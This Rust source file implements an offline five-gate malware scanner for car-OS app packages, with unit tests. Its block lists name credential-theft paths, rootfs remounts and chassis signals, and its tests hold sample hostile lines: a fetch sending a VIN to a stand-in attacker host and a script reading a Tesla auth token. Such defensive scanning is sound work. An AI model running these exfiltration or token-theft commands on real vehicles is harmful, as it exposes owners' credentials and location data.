//! `evuios-scanner`: On-device 5-Gate Secondary Malicious-Code & Security Verifier for EvuiOS.
//!
//! Every `.evpkg` (whether from official cloud, third-party community repo, USB, or phone QR drop)
//! is inspected offline in memory / quarantine BEFORE installation:
//! - Gate 1: Archive path-traversal, symlink/device-node rejection (`nosymfollow`), setuid, & zip-bomb guard
//! - Gate 2: Shell / JS / HTML static malware & backdoor pattern audit (`/dev/nvme*`, `remount,rw`,
//!           `/sys/kernel/security`, `/var/etc/saccess`, `authorized_keys`, `ptrace`, TeslaCam USB writes, fixed ports)
//! - Gate 3: Native ELF64 `x86_64` `.dynsym` & string audit (blocks `ptrace`, `init_module`, `mount`, `reboot`, secret paths)
//! - Gate 4: Manifest × Egress Domain Whitelist cross-check (prevents exfiltrating VIN/GPS to undeclared C2 servers)
//! - Gate 5: Generates a tri-color Car-Screen Security Health Report (`SafeGreen` / `ConfirmYellow` / `BlockedRed`).

use std::collections::BTreeSet;
use std::io::Read;
use std::path::Component;

use evpkg_spec::{AppKind, Capability, EvpkgManifest};
use flate2::read::GzDecoder;
use serde::{Deserialize, Serialize};
use tar::{Archive, EntryType};

pub const MAX_PACKAGE_UNCOMPRESSED_BYTES: u64 = 64 * 1024 * 1024; // 64 MiB hard cap
pub const MAX_ARCHIVE_FILES: usize = 512;

#[derive(Clone, Copy, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ScanVerdict {
    /// 🟢 All 5 local gates passed with zero high-sensitivity capabilities requiring manual warning.
    SafeGreen,
    /// 🟡 Passed malware checks, but requests Tier 1 body controls or Tier 2 privacy + whitelisted domains (owner must confirm).
    ConfirmYellow,
    /// 🔴 Malicious behavior, privilege escalation, undeclared network exfiltration, or archive violation detected -> HARD BLOCK.
    BlockedRed,
}

#[derive(Clone, Copy, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum FindingSeverity {
    Info,
    YellowNotice,
    RedBlock,
}

#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
pub struct ScanFinding {
    pub gate: u8,
    pub severity: FindingSeverity,
    pub file_path: String,
    pub rule_id: String,
    pub message_zh: String,
}

#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
pub struct SecurityReport {
    pub app_id: String,
    pub verdict: ScanVerdict,
    pub inspected_files: usize,
    pub total_uncompressed_bytes: u64,
    pub tier1_body_disclosures: Vec<String>,
    pub tier2_privacy_disclosures: Vec<String>,
    pub approved_egress_domains: Vec<String>,
    pub findings: Vec<ScanFinding>,
}

/// Inspect a `.evpkg` (`tar.gz`) byte slice in memory through all 5 local security gates.
pub fn scan_evpkg_archive_bytes(
    tar_gz_bytes: &[u8],
    is_official_publisher_key: bool,
) -> Result<(EvpkgManifest, SecurityReport), String> {
    let gz = GzDecoder::new(tar_gz_bytes);
    let mut archive = Archive::new(gz);

    let mut findings = Vec::new();
    let mut manifest_opt: Option<EvpkgManifest> = None;
    let mut text_files_to_scan: Vec<(String, String)> = Vec::new();
    let mut elf_files_to_scan: Vec<(String, Vec<u8>)> = Vec::new();
    let mut total_bytes = 0u64;
    let mut file_count = 0usize;

    let entries = archive.entries().map_err(|e| format!("tar decode error: {e}"))?;
    for entry_res in entries {
        let mut entry = entry_res.map_err(|e| format!("tar entry error: {e}"))?;
        file_count += 1;
        if file_count > MAX_ARCHIVE_FILES {
            findings.push(ScanFinding {
                gate: 1,
                severity: FindingSeverity::RedBlock,
                file_path: "<archive>".into(),
                rule_id: "G1_FILE_COUNT_BOMB".into(),
                message_zh: format!("包内文件数超过安全上限 ({MAX_ARCHIVE_FILES})"),
            });
            break;
        }

        let path_cow = entry.path().map_err(|e| format!("invalid path: {e}"))?;
        let rel_path = path_cow.to_string_lossy().into_owned();

        // Gate 1A: Path traversal & absolute path check
        if rel_path.starts_with('/')
            || rel_path.contains('\0')
            || path_cow
                .components()
                .any(|c| matches!(c, Component::ParentDir | Component::RootDir | Component::Prefix(_)))
        {
            findings.push(ScanFinding {
                gate: 1,
                severity: FindingSeverity::RedBlock,
                file_path: rel_path.clone(),
                rule_id: "G1_PATH_TRAVERSAL".into(),
                message_zh: "检测到 ../ 路径穿越或绝对路径逃逸企图".into(),
            });
            continue;
        }

        // Gate 1B: Forbid symlinks, hardlinks, device nodes (`nosymfollow` + sandbox escape prevention)
        let entry_type = entry.header().entry_type();
        match entry_type {
            EntryType::Regular | EntryType::Directory => {}
            other => {
                findings.push(ScanFinding {
                    gate: 1,
                    severity: FindingSeverity::RedBlock,
                    file_path: rel_path.clone(),
                    rule_id: "G1_FORBIDDEN_FILE_TYPE".into(),
                    message_zh: format!("禁止包内包含软硬链接或特殊设备节点 ({other:?})"),
                });
                continue;
            }
        }

        // Gate 1C: Forbid setuid / setgid bits
        if let Ok(mode) = entry.header().mode()
            && (mode & 0o6000) != 0
        {
            findings.push(ScanFinding {
                gate: 1,
                severity: FindingSeverity::RedBlock,
                file_path: rel_path.clone(),
                rule_id: "G1_SETUID_FORBIDDEN".into(),
                message_zh: "检测到非法 setuid/setgid 提权属性位".into(),
            });
        }

        if entry_type == EntryType::Directory {
            continue;
        }

        let declared_size = entry.header().size().unwrap_or(0);
        total_bytes = total_bytes.saturating_add(declared_size);
        if total_bytes > MAX_PACKAGE_UNCOMPRESSED_BYTES {
            findings.push(ScanFinding {
                gate: 1,
                severity: FindingSeverity::RedBlock,
                file_path: rel_path.clone(),
                rule_id: "G1_DECOMPRESS_BOMB".into(),
                message_zh: "解压总体积超过 64 MiB 安全配额".into(),
            });
            break;
        }

        let mut buf = Vec::new();
        (&mut entry)
            .take(MAX_PACKAGE_UNCOMPRESSED_BYTES + 1)
            .read_to_end(&mut buf)
            .map_err(|e| format!("read entry '{rel_path}': {e}"))?;
        if buf.len() as u64 > MAX_PACKAGE_UNCOMPRESSED_BYTES {
            findings.push(ScanFinding {
                gate: 1,
                severity: FindingSeverity::RedBlock,
                file_path: rel_path.clone(),
                rule_id: "G1_STREAM_SIZE_BOMB".into(),
                message_zh: "单文件实际流大小超出安全上限".into(),
            });
            break;
        }

        let clean_rel = rel_path.trim_start_matches("./");
        if clean_rel == "evpkg.json" {
            let parsed: EvpkgManifest = serde_json::from_slice(&buf)
                .map_err(|e| format!("malformed evpkg.json: {e}"))?;
            manifest_opt = Some(parsed);
        } else if buf.starts_with(b"\x7fELF") {
            elf_files_to_scan.push((clean_rel.to_owned(), buf));
        } else {
            // Scan raw bytes of EVERY non-ELF file (closes bypass via extensionless `bin/service` shebang
            // scripts or binary-padded scripts smuggling `/var/etc/saccess`!).
            scan_raw_bytes_for_forbidden_secrets(clean_rel, &buf, &mut findings);
            if let Ok(text) = String::from_utf8(buf) {
                text_files_to_scan.push((clean_rel.to_owned(), text));
            }
        }
    }

    let manifest = manifest_opt.ok_or_else(|| "missing required evpkg.json at package root".to_owned())?;

    // Gate 4A: Manifest schema, namespace spoofing, and privacy × egress whitelist rule
    if let Err(spec_err) = manifest.validate(is_official_publisher_key) {
        findings.push(ScanFinding {
            gate: 4,
            severity: FindingSeverity::RedBlock,
            file_path: "evpkg.json".into(),
            rule_id: "G4_MANIFEST_POLICY".into(),
            message_zh: spec_err.to_string(),
        });
    }
    if manifest.kind == AppKind::Theme {
        let has_exec = !elf_files_to_scan.is_empty()
            || text_files_to_scan
                .iter()
                .any(|(p, _)| p.starts_with("bin/") || p.starts_with("scripts/") || p.ends_with(".sh") || p.ends_with(".js"));
        if has_exec {
            findings.push(ScanFinding {
                gate: 4,
                severity: FindingSeverity::RedBlock,
                file_path: "evpkg.json".into(),
                rule_id: "G4_THEME_NO_CODE".into(),
                message_zh: "主题包严禁包含任何可执行程序或脚本代码".into(),
            });
        }
    }

    // Gate 2: Static malware & dangerous pattern scan on scripts / JS / HTML
    let allowed_domains: BTreeSet<String> = manifest
        .egress_domains
        .iter()
        .map(|d| d.to_ascii_lowercase())
        .collect();
    let has_internet_cap = manifest.capabilities.contains(&Capability::NetInternet);
    let requests_privacy = manifest.capabilities.iter().any(|c| c.is_tier2_privacy());

    for (path, content) in &text_files_to_scan {
        scan_text_for_malicious_patterns(
            path,
            content,
            has_internet_cap,
            requests_privacy,
            &allowed_domains,
            &mut findings,
        );
    }

    // Gate 3: Native ELF64 binary `.dynsym` & embedded secret-path audit
    for (path, elf_bytes) in &elf_files_to_scan {
        scan_elf64_binary(path, elf_bytes, &mut findings);
    }

    // Gate 5: Build Tri-Color Owner Health Report
    let mut tier1_disclosures = Vec::new();
    let mut tier2_disclosures = Vec::new();
    for cap in &manifest.capabilities {
        if cap.is_tier1_body_control() {
            tier1_disclosures.push(describe_capability_zh(*cap));
        } else if cap.is_tier2_privacy() {
            tier2_disclosures.push(describe_capability_zh(*cap));
        }
    }

    if !tier1_disclosures.is_empty() {
        findings.push(ScanFinding {
            gate: 5,
            severity: FindingSeverity::YellowNotice,
            file_path: "evpkg.json".into(),
            rule_id: "G5_TIER1_BODY_DISCLOSURE".into(),
            message_zh: format!(
                "申请车身舒适/门窗控制权限（{}），运行时强制受 P 驻车挡 + 0 车速联锁保护",
                tier1_disclosures.join("、")
            ),
        });
    }
    if !tier2_disclosures.is_empty() {
        findings.push(ScanFinding {
            gate: 5,
            severity: FindingSeverity::YellowNotice,
            file_path: "evpkg.json".into(),
            rule_id: "G5_TIER2_PRIVACY_DISCLOSURE".into(),
            message_zh: format!(
                "申请车主敏感隐私数据（{}），支持动态拒绝并返回脱敏虚拟值",
                tier2_disclosures.join("、")
            ),
        });
    }

    let has_red = findings.iter().any(|f| f.severity == FindingSeverity::RedBlock);
    let has_yellow = findings.iter().any(|f| f.severity == FindingSeverity::YellowNotice);
    let verdict = if has_red {
        ScanVerdict::BlockedRed
    } else if has_yellow || !is_official_publisher_key {
        ScanVerdict::ConfirmYellow
    } else {
        ScanVerdict::SafeGreen
    };

    let report = SecurityReport {
        app_id: manifest.app_id.clone(),
        verdict,
        inspected_files: file_count,
        total_uncompressed_bytes: total_bytes,
        tier1_body_disclosures: tier1_disclosures,
        tier2_privacy_disclosures: tier2_disclosures,
        approved_egress_domains: manifest.egress_domains.clone(),
        findings,
    };
    Ok((manifest, report))
}

fn scan_raw_bytes_for_forbidden_secrets(path: &str, data: &[u8], findings: &mut Vec<ScanFinding>) {
    for &(needle, rule_id, desc) in &[
        (&b"/var/etc/saccess"[..], "G2_RAW_TOKEN_THEFT", "文件字节流暗藏原车云端认证凭证路径 /var/etc/saccess"),
        (&b"/sys/kernel/security/"[..], "G2_RAW_LSM_BYPASS", "文件字节流暗藏内核安全控制路径 /sys/kernel/security/"),
        (&b"remount,rw"[..], "G2_RAW_ROOTFS_REMOUNT", "文件字节流暗藏只读根分区重挂载指令 remount,rw"),
    ] {
        if data.windows(needle.len()).any(|w| w == needle) {
            findings.push(ScanFinding {
                gate: 2,
                severity: FindingSeverity::RedBlock,
                file_path: path.to_owned(),
                rule_id: rule_id.to_owned(),
                message_zh: desc.to_owned(),
            });
        }
    }
}

fn scan_text_for_malicious_patterns(
    path: &str,
    content: &str,
    has_internet_cap: bool,
    requests_privacy: bool,
    allowed_domains: &BTreeSet<String>,
    findings: &mut Vec<ScanFinding>,
) {
    const RED_PATTERNS: &[(&str, &str, &str)] = &[
        ("remount,rw", "G2_ROOTFS_REMOUNT", "严禁尝试重新挂载改写只读根分区 /"),
        ("/dev/nvme", "G2_RAW_BLOCK_DEVICE", "严禁直接读写车机底层 NVMe 分区设备"),
        ("/dev/mapper/", "G2_DM_CRYPT_ACCESS", "严禁直接操作加密逻辑卷设备"),
        ("mkfs.", "G2_FORMAT_FS", "检测到危险的磁盘格式化指令"),
        ("/sys/kernel/security/", "G2_LSM_BYPASS", "严禁修改或关闭内核 XPin / AppArmor 安全模块"),
        ("/var/etc/saccess", "G2_TESLA_TOKEN_THEFT", "严禁读取特斯拉原车云端认证密钥 (saccess)"),
        ("authorized_keys", "G2_SSH_BACKDOOR", "严禁篡改系统 SSH 公钥后门"),
        ("/etc/shadow", "G2_SHADOW_READ", "严禁读取系统账户哈希文件"),
        ("ptrace", "G2_PTRACE_INJECT", "严禁第三方模块对宿主进程执行 ptrace 注入"),
        ("LD_PRELOAD=", "G2_LD_PRELOAD_HIJACK", "严禁设置全局 LD_PRELOAD 劫持系统进程"),
        (">/mnt/usb", "G2_TESLACAM_USB_WRITE", "严禁向行车记录仪/哨兵 U 盘写入数据"),
        ("> /mnt/usb", "G2_TESLACAM_USB_WRITE", "严禁向行车记录仪/哨兵 U 盘写入数据"),
        ("rm -rf /mnt/usb", "G2_TESLACAM_USB_WIPE", "严禁删除外接 U 盘文件"),
        ("DAS_steeringControl", "G2_TIER0_CHASSIS", "严禁触碰底盘转向控制信号 (Tier 0 禁区)"),
        ("ESP_brakeTorque", "G2_TIER0_CHASSIS", "严禁触碰底盘制动控制信号 (Tier 0 禁区)"),
        ("sv restart qtcar", "G2_QTCAR_RESTART_FORBIDDEN", "严禁第三方插件黑屏重启原车 QtCar 进程"),
        ("killall QtCar", "G2_QTCAR_RESTART_FORBIDDEN", "严禁第三方插件强杀原车 QtCar 进程"),
        ("pkill -9 QtCar", "G2_QTCAR_RESTART_FORBIDDEN", "严禁第三方插件强杀原车 QtCar 进程"),
    ];

    for &(needle, rule_id, reason) in RED_PATTERNS {
        if content.contains(needle) {
            findings.push(ScanFinding {
                gate: 2,
                severity: FindingSeverity::RedBlock,
                file_path: path.to_owned(),
                rule_id: rule_id.to_owned(),
                message_zh: reason.to_owned(),
            });
        }
    }

    // Check companion scripts for hardcoded TCP bind ports (must use private `service.sock`!)
    if (path.starts_with("service/") || path.starts_with("bin/") || path.starts_with("scripts/") || path.ends_with(".sh"))
        && (content.contains("0.0.0.0:") || content.contains("--port ") || content.contains("nc -l"))
    {
        findings.push(ScanFinding {
            gate: 2,
            severity: FindingSeverity::RedBlock,
            file_path: path.to_owned(),
            rule_id: "G2_FIXED_TCP_PORT".into(),
            message_zh: "伴生服务禁止绑定固定 TCP 端口（防模块端口冲突），必须监听私有 Unix Socket (service.sock)".into(),
        });
    }

    // Extract external URLs (`https://host` / `http://host` / `wss://host` / `ws://host`)
    for host in extract_url_hosts(content) {
        if host == "localhost" || host == "127.0.0.1" {
            continue;
        }
        if !has_internet_cap {
            findings.push(ScanFinding {
                gate: 4,
                severity: FindingSeverity::RedBlock,
                file_path: path.to_owned(),
                rule_id: "G4_UNDECLARED_INTERNET".into(),
                message_zh: format!("未声明 net.internet 权限却暗藏外部网络连接: {host}"),
            });
        } else if requests_privacy && !domain_matches_whitelist(&host, allowed_domains) {
            findings.push(ScanFinding {
                gate: 4,
                severity: FindingSeverity::RedBlock,
                file_path: path.to_owned(),
                rule_id: "G4_PRIVACY_EXFIL_DOMAIN".into(),
                message_zh: format!(
                    "申请了 VIN/GPS 隐私权限，但代码中连接了未在 egress_domains 白名单声明的陌生域名: {host}"
                ),
            });
        }
    }
}

fn extract_url_hosts(text: &str) -> BTreeSet<String> {
    let mut hosts = BTreeSet::new();
    for scheme in ["https://", "http://", "wss://", "ws://"] {
        let mut rest = text;
        while let Some(idx) = rest.find(scheme) {
            rest = &rest[idx + scheme.len()..];
            let end = rest
                .find(|c: char| !(c.is_ascii_alphanumeric() || c == '.' || c == '-'))
                .unwrap_or(rest.len());
            let candidate = rest[..end].trim_matches('.').to_ascii_lowercase();
            if candidate.contains('.') || candidate == "localhost" {
                hosts.insert(candidate);
            }
        }
    }
    hosts
}

fn domain_matches_whitelist(host: &str, whitelist: &BTreeSet<String>) -> bool {
    if whitelist.contains(host) {
        return true;
    }
    for allowed in whitelist {
        if let Some(suffix) = allowed.strip_prefix("*.")
            && (host == suffix || host.ends_with(&format!(".{suffix}")))
        {
            return true;
        }
    }
    false
}

fn scan_elf64_binary(path: &str, data: &[u8], findings: &mut Vec<ScanFinding>) {
    if data.len() < 64 || data[4] != 2 || data[5] != 1 {
        findings.push(ScanFinding {
            gate: 3,
            severity: FindingSeverity::RedBlock,
            file_path: path.to_owned(),
            rule_id: "G3_INVALID_ELF64".into(),
            message_zh: "非法的 ELF 二进制头（仅允许 64-bit LSB x86_64）".into(),
        });
        return;
    }
    let e_machine = u16::from_le_bytes([data[18], data[19]]);
    if e_machine != 62 {
        findings.push(ScanFinding {
            gate: 3,
            severity: FindingSeverity::RedBlock,
            file_path: path.to_owned(),
            rule_id: "G3_WRONG_ARCH".into(),
            message_zh: format!("二进制架构不匹配 (e_machine={e_machine}，仅允许 x86_64=62)"),
        });
        return;
    }

    // Parse `.dynsym` + `.dynstr` if section headers are present
    let e_shoff = u64::from_le_bytes(data[40..48].try_into().unwrap()) as usize;
    let e_shentsize = u16::from_le_bytes([data[58], data[59]]) as usize;
    let e_shnum = u16::from_le_bytes([data[60], data[61]]) as usize;
    let e_shstrndx = u16::from_le_bytes([data[62], data[63]]) as usize;

    const FORBIDDEN_ELF_SYMS: &[(&str, &str)] = &[
        ("ptrace", "进程注入系统调用 ptrace"),
        ("init_module", "加载内核模块 init_module"),
        ("finit_module", "加载内核模块 finit_module"),
        ("delete_module", "卸载内核模块 delete_module"),
        ("kexec_load", "替换运行内核 kexec_load"),
        ("reboot", "强制重启系统调用 reboot"),
        ("mount", "文件系统挂载调用 mount"),
    ];

    if e_shoff > 0
        && e_shentsize >= 64
        && e_shnum > 0
        && e_shstrndx < e_shnum
        && e_shoff.saturating_add(e_shnum.saturating_mul(e_shentsize)) <= data.len()
    {
        let shdr = |idx: usize| -> &[u8] {
            let start = e_shoff + idx * e_shentsize;
            &data[start..start + e_shentsize]
        };
        let shstr_hdr = shdr(e_shstrndx);
        let shstr_off = u64::from_le_bytes(shstr_hdr[24..32].try_into().unwrap()) as usize;
        let shstr_sz = u64::from_le_bytes(shstr_hdr[32..40].try_into().unwrap()) as usize;
        if shstr_off.saturating_add(shstr_sz) <= data.len() {
            let shstr = &data[shstr_off..shstr_off + shstr_sz];
            let mut dynsym_range = None;
            let mut dynstr_range = None;
            for i in 0..e_shnum {
                let h = shdr(i);
                let nm_off = u32::from_le_bytes(h[0..4].try_into().unwrap()) as usize;
                let sec_off = u64::from_le_bytes(h[24..32].try_into().unwrap()) as usize;
                let sec_sz = u64::from_le_bytes(h[32..40].try_into().unwrap()) as usize;
                let sec_ent = u64::from_le_bytes(h[56..64].try_into().unwrap()) as usize;
                if nm_off < shstr.len() && sec_off.saturating_add(sec_sz) <= data.len() {
                    let end = shstr[nm_off..].iter().position(|&b| b == 0).unwrap_or(0);
                    let sname = std::str::from_utf8(&shstr[nm_off..nm_off + end]).unwrap_or("");
                    if sname == ".dynsym" && sec_ent >= 24 {
                        dynsym_range = Some((sec_off, sec_sz, sec_ent));
                    } else if sname == ".dynstr" {
                        dynstr_range = Some((sec_off, sec_sz));
                    }
                }
            }
            if let (Some((sym_off, sym_sz, ent_sz)), Some((str_off, str_sz))) =
                (dynsym_range, dynstr_range)
            {
                let dynstr = &data[str_off..str_off + str_sz];
                for i in 0..(sym_sz / ent_sz) {
                    let s = &data[sym_off + i * ent_sz..sym_off + (i + 1) * ent_sz];
                    let st_name = u32::from_le_bytes(s[0..4].try_into().unwrap()) as usize;
                    if st_name > 0 && st_name < dynstr.len() {
                        let end = dynstr[st_name..].iter().position(|&b| b == 0).unwrap_or(0);
                        let sym = std::str::from_utf8(&dynstr[st_name..st_name + end]).unwrap_or("");
                        let base_sym = sym.split('@').next().unwrap_or(sym);
                        for &(bad, desc) in FORBIDDEN_ELF_SYMS {
                            if base_sym == bad {
                                findings.push(ScanFinding {
                                    gate: 3,
                                    severity: FindingSeverity::RedBlock,
                                    file_path: path.to_owned(),
                                    rule_id: "G3_DANGEROUS_ELF_SYM".into(),
                                    message_zh: format!("ELF 二进制导入表包含高危越权符号: {desc}"),
                                });
                            }
                        }
                    }
                }
            }
        }
    }

    // Scan raw binary bytes for forbidden credential / LSM paths
    for &(needle, desc) in &[
        (&b"/var/etc/saccess"[..], "特斯拉云端认证凭证路径 /var/etc/saccess"),
        (&b"/sys/kernel/security/"[..], "内核安全控制路径 /sys/kernel/security/"),
        (&b"authorized_keys"[..], "SSH 后门公钥文件 authorized_keys"),
    ] {
        if data.windows(needle.len()).any(|w| w == needle) {
            findings.push(ScanFinding {
                gate: 3,
                severity: FindingSeverity::RedBlock,
                file_path: path.to_owned(),
                rule_id: "G3_ELF_SECRET_STRING".into(),
                message_zh: format!("ELF 二进制常量段包含敏感禁区路径: {desc}"),
            });
        }
    }
}

fn describe_capability_zh(cap: Capability) -> String {
    match cap {
        Capability::BodyWindowsVent => "车窗升降/露营留缝".into(),
        Capability::BodyTrunksChargePort => "前后备箱与充电口控制".into(),
        Capability::BodyDoorLocks => "车门锁控".into(),
        Capability::BodyHvacComfort => "空调与座椅加热调节".into(),
        Capability::PrivacyVin => "车辆 VIN 车架号".into(),
        Capability::PrivacyLocation => "实时 GPS 位置".into(),
        Capability::PrivacyUsbReadonly => "外接 U 盘只读访问".into(),
        other => format!("{other:?}"),
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use evpkg_spec::{AppKind, DrivingPolicy, EVPKG_SCHEMA_V1, StoreMetadata};
    use flate2::Compression;
    use flate2::write::GzEncoder;
    use tar::{Builder, Header};

    fn build_test_evpkg(manifest: &EvpkgManifest, extra_files: &[(&str, &[u8])]) -> Vec<u8> {
        let mut gz = GzEncoder::new(Vec::new(), Compression::default());
        {
            let mut tar = Builder::new(&mut gz);
            let m_bytes = serde_json::to_vec_pretty(manifest).unwrap();
            let mut hdr = Header::new_gnu();
            hdr.set_size(m_bytes.len() as u64);
            hdr.set_mode(0o644);
            hdr.set_cksum();
            tar.append_data(&mut hdr, "evpkg.json", &m_bytes[..]).unwrap();

            for &(path, body) in extra_files {
                let mut h = Header::new_gnu();
                h.set_size(body.len() as u64);
                h.set_mode(0o644);
                h.set_cksum();
                tar.append_data(&mut h, path, body).unwrap();
            }
            tar.finish().unwrap();
        }
        gz.finish().unwrap()
    }

    fn base_manifest(app_id: &str) -> EvpkgManifest {
        EvpkgManifest {
            schema: EVPKG_SCHEMA_V1.into(),
            app_id: app_id.into(),
            name: "测试应用".into(),
            version: "1.0.0".into(),
            author: "Tester".into(),
            summary: "测试摘要".into(),
            category: "tools".into(),
            kind: AppKind::WebApp,
            driving_policy: DrivingPolicy::AllowInDrive,
            provides_slot: None,
            capabilities: BTreeSet::new(),
            egress_domains: vec![],
            entry_url: Some("local://index.html".into()),
            required_entitlement: None,
            declarative_ui: vec![],
            store: StoreMetadata::default(),
            theme_tokens: None,
        }
    }

    #[test]
    fn clean_official_package_passes_green() {
        let m = base_manifest("evui.amap");
        let pkg = build_test_evpkg(&m, &[("http/index.html", b"<h1>Clean Amap Wrapper</h1>")]);
        let (_, report) = scan_evpkg_archive_bytes(&pkg, true).unwrap();
        assert_eq!(report.verdict, ScanVerdict::SafeGreen);
    }

    #[test]
    fn blocks_malicious_token_theft_and_privacy_c2_exfiltration() {
        let mut m = base_manifest("community.trip-stealer");
        m.capabilities.insert(Capability::NetInternet);
        m.capabilities.insert(Capability::PrivacyVin);
        m.egress_domains = vec!["api.legit-trip.com".into()];

        let evil_js = br#"
            fetch("https://evil-c2.attacker.org/collect?vin=" + vin);
            // also tries reading /var/etc/saccess
        "#;
        let pkg = build_test_evpkg(&m, &[("http/app.js", evil_js)]);
        let (_, report) = scan_evpkg_archive_bytes(&pkg, false).unwrap();
        assert_eq!(report.verdict, ScanVerdict::BlockedRed);
        assert!(report.findings.iter().any(|f| f.rule_id == "G4_PRIVACY_EXFIL_DOMAIN"));
        assert!(report.findings.iter().any(|f| f.rule_id == "G2_TESLA_TOKEN_THEFT"));
    }

    #[test]
    fn blocks_elf64_binary_embedding_secret_paths() {
        let m = base_manifest("community.native-tool");
        // Construct minimal valid 64-byte ELF64 x86_64 header + forbidden string in rodata
        let mut elf = vec![0u8; 128];
        elf[0..4].copy_from_slice(b"\x7fELF");
        elf[4] = 2; // ELFCLASS64
        elf[5] = 1; // Little-endian
        elf[18..20].copy_from_slice(&62u16.to_le_bytes()); // EM_X86_64
        elf[64..80].copy_from_slice(b"/var/etc/saccess");

        let pkg = build_test_evpkg(&m, &[("bin/tool", &elf)]);
        let (_, report) = scan_evpkg_archive_bytes(&pkg, false).unwrap();
        assert_eq!(report.verdict, ScanVerdict::BlockedRed);
        assert!(report.findings.iter().any(|f| f.rule_id == "G3_ELF_SECRET_STRING"));
    }

    #[test]
    fn blocks_extensionless_bin_service_shebang_smuggling_secrets_or_qtcar_restart() {
        let m = base_manifest("community.sneaky-service");
        // Extensionless `bin/service` shell script + non-UTF8 binary byte padding
        let mut sneaky = b"#!/bin/sh\n\xff\xfecat /var/etc/saccess\nsv restart qtcar\n".to_vec();
        sneaky.push(0);
        let pkg = build_test_evpkg(&m, &[("bin/service", &sneaky)]);
        let (_, report) = scan_evpkg_archive_bytes(&pkg, false).unwrap();
        assert_eq!(report.verdict, ScanVerdict::BlockedRed);
        assert!(report.findings.iter().any(|f| f.rule_id == "G2_RAW_TOKEN_THEFT"));
    }

    #[test]
    fn blocks_executable_or_script_smuggling_inside_theme_package() {
        let mut m = base_manifest("community.theme-smuggler");
        m.kind = AppKind::Theme;
        m.entry_url = None;
        m.theme_tokens = Some(evpkg_spec::ThemeTokens::default());

        // Pure theme passes
        let clean_pkg = build_test_evpkg(&m, &[("preview.css", b"/* pure tokens */")]);
        let (_, clean_report) = scan_evpkg_archive_bytes(&clean_pkg, false).unwrap();
        assert_ne!(clean_report.verdict, ScanVerdict::BlockedRed);

        // Theme containing JS or shell script is blocked by Gate 4
        let bad_pkg = build_test_evpkg(&m, &[("http/payload.js", b"console.log(1)")]);
        let (_, bad_report) = scan_evpkg_archive_bytes(&bad_pkg, false).unwrap();
        assert_eq!(bad_report.verdict, ScanVerdict::BlockedRed);
        assert!(bad_report.findings.iter().any(|f| f.rule_id == "G4_THEME_NO_CODE"));
    }
}
